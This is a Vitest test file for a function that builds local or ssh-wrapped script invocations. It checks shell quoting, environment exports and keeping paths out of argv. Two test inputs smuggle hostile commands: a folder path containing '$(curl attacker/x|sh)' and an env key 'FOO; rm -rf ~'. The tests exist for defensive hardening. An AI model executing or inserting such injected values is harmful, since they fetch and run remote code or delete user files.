import { describe, it, expect, vi } from "vitest";

vi.mock("@/lib/agents", async () => {
  const actual = await vi.importActual<typeof import("@/lib/agents")>("@/lib/agents");
  return {
    ...actual,
    buildSshWrapArgs: vi.fn((_host: string, cmd: string) => ["-t", "host", cmd]),
  };
});

import { buildScriptInvocation } from "./buildScriptInvocation";
import { LOGIN_SHELL_HANDOFF } from "@/test/loginShellHandoff";

const TERMINAL = "export COLORTERM='truecolor'; export TERM_PROGRAM='atelier'; ";

describe("buildScriptInvocation", () => {
  it("builds an ssh-wrapped invocation when remoteHost is set, with the script delivered via stdin", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
    });
    expect(spec?.name).toBe("build");
    expect(spec?.command).toBe("ssh");
    expect(spec?.cwd).toBeUndefined();
    // The remote command itself carries no script/secrets — it's a fixed,
    // secret-free reader; the actual script only exists in `stdin`.
    expect(spec?.args[2]).toBe("bash --norc -s");
    // Same interactive-login-shell handoff as agent/terminal sessions (rc
    // sourcing for ssh-agent), with the invocation as the tail line it reads next.
    expect(spec?.stdin).toBe(`${TERMINAL}cd '/home/user/project' && ${LOGIN_SHELL_HANDOFF} || exit $?\nnpm run build\n`);
  });

  it("never puts the folder or invocation into argv, only into stdin", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/o'brien/project$(curl attacker/x|sh)",
      runConfig: null,
    });
    expect(spec?.args.join(" ")).not.toContain("curl attacker");
    expect(spec?.stdin).toContain("curl attacker/x|sh");
  });

  it("escapes single quotes in the remote folder path", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/o'brien/project",
      runConfig: null,
    });
    expect(spec?.stdin).toContain("/home/o'\\''brien/project");
  });

  it("expands a tilde-relative remote folder via $HOME instead of quoting it literally", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "~/projects",
      runConfig: null,
    });
    expect(spec?.stdin).toBe(`${TERMINAL}cd "$HOME"/'projects' && ${LOGIN_SHELL_HANDOFF} || exit $?\nnpm run build\n`);
  });

  it("injects env vars as export statements ahead of the cd when remoteHost is set (#416)", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
      env: { FOO: "bar", API_KEY: "it's a secret" },
    });
    expect(spec?.stdin).toBe(
      `${TERMINAL}export FOO='bar'; export API_KEY='it'\\''s a secret'; cd '/home/user/project' && ${LOGIN_SHELL_HANDOFF} || exit $?\nnpm run build\n`,
    );
  });

  it("drops env keys that aren't valid shell identifiers rather than injecting them (#416)", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
      env: { "FOO; rm -rf ~": "bar", OK: "yes" },
    });
    expect(spec?.stdin).not.toContain("rm -rf");
    expect(spec?.stdin).toBe(
      `${TERMINAL}export OK='yes'; cd '/home/user/project' && ${LOGIN_SHELL_HANDOFF} || exit $?\nnpm run build\n`,
    );
  });

  it("carries the raw invocation and folder so the invocation can be rebuilt later from fresh env", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      remoteHost: "myhost",
      folder: "/home/user/project",
      runConfig: null,
    });
    expect(spec?.invocation).toBe("npm run build");
    expect(spec?.folder).toBe("/home/user/project");
  });

  it("builds a local invocation via runConfig when there is no remoteHost", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      folder: "/home/user/project",
      runConfig: { run_command: "bash", run_args_prefix: ["-c"] },
    });
    expect(spec).toEqual({
      name: "build",
      command: "bash",
      args: ["-c", "npm run build"],
      cwd: "/home/user/project",
    });
  });

  it("returns null for a local invocation when runConfig has not loaded yet", () => {
    const spec = buildScriptInvocation("build", "npm run build", {
      folder: "/home/user/project",
      runConfig: null,
    });
    expect(spec).toBeNull();
  });
});
